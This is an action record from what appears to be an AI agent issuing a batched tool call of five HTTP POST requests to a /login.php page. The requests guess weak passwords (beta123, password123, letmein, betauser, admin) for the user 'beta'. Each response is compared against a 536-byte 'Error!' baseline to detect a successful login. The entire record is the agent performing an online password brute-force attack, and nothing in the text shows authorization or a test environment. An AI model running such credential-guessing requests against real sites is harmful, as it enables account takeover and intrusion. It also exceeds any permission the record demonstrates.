# Action Call Record

## Action

- Name: tool_compose
- Human Readable Thought: 

## Params

```json
{"@action":"tool_compose","identifier":"beta_password_brute_batch","next_movements":[{"id":"beta_password_bruteforce","op":"doing"}],"tool_compose_payload":"[{\"call_id\":\"pw_beta123\",\"tool_name\":\"do_http_request\",\"call_intent\":\"POST /login.php username=beta\u0026password=beta123，与536字节Error!基线对比，出现Welcome/跳转/非Error内容即弱口令命中\",\"depends_on\":[]},{\"call_id\":\"pw_password123\",\"tool_name\":\"do_http_request\",\"call_intent\":\"POST /login.php username=beta\u0026password=password123，对比Error!基线判定弱口令\",\"depends_on\":[]},{\"call_id\":\"pw_letmein\",\"tool_name\":\"do_http_request\",\"call_intent\":\"POST /login.php username=beta\u0026password=letmein，对比Error!基线判定弱口令\",\"depends_on\":[]},{\"call_id\":\"pw_betauser\",\"tool_name\":\"do_http_request\",\"call_intent\":\"POST /login.php username=beta\u0026password=betauser，对比Error!基线判定弱口令\",\"depends_on\":[]},{\"call_id\":\"pw_admin\",\"tool_name\":\"do_http_request\",\"call_intent\":\"POST /login.php username=beta\u0026password=admin，对比Error!基线判定弱口令\",\"depends_on\":[]}]"}
```

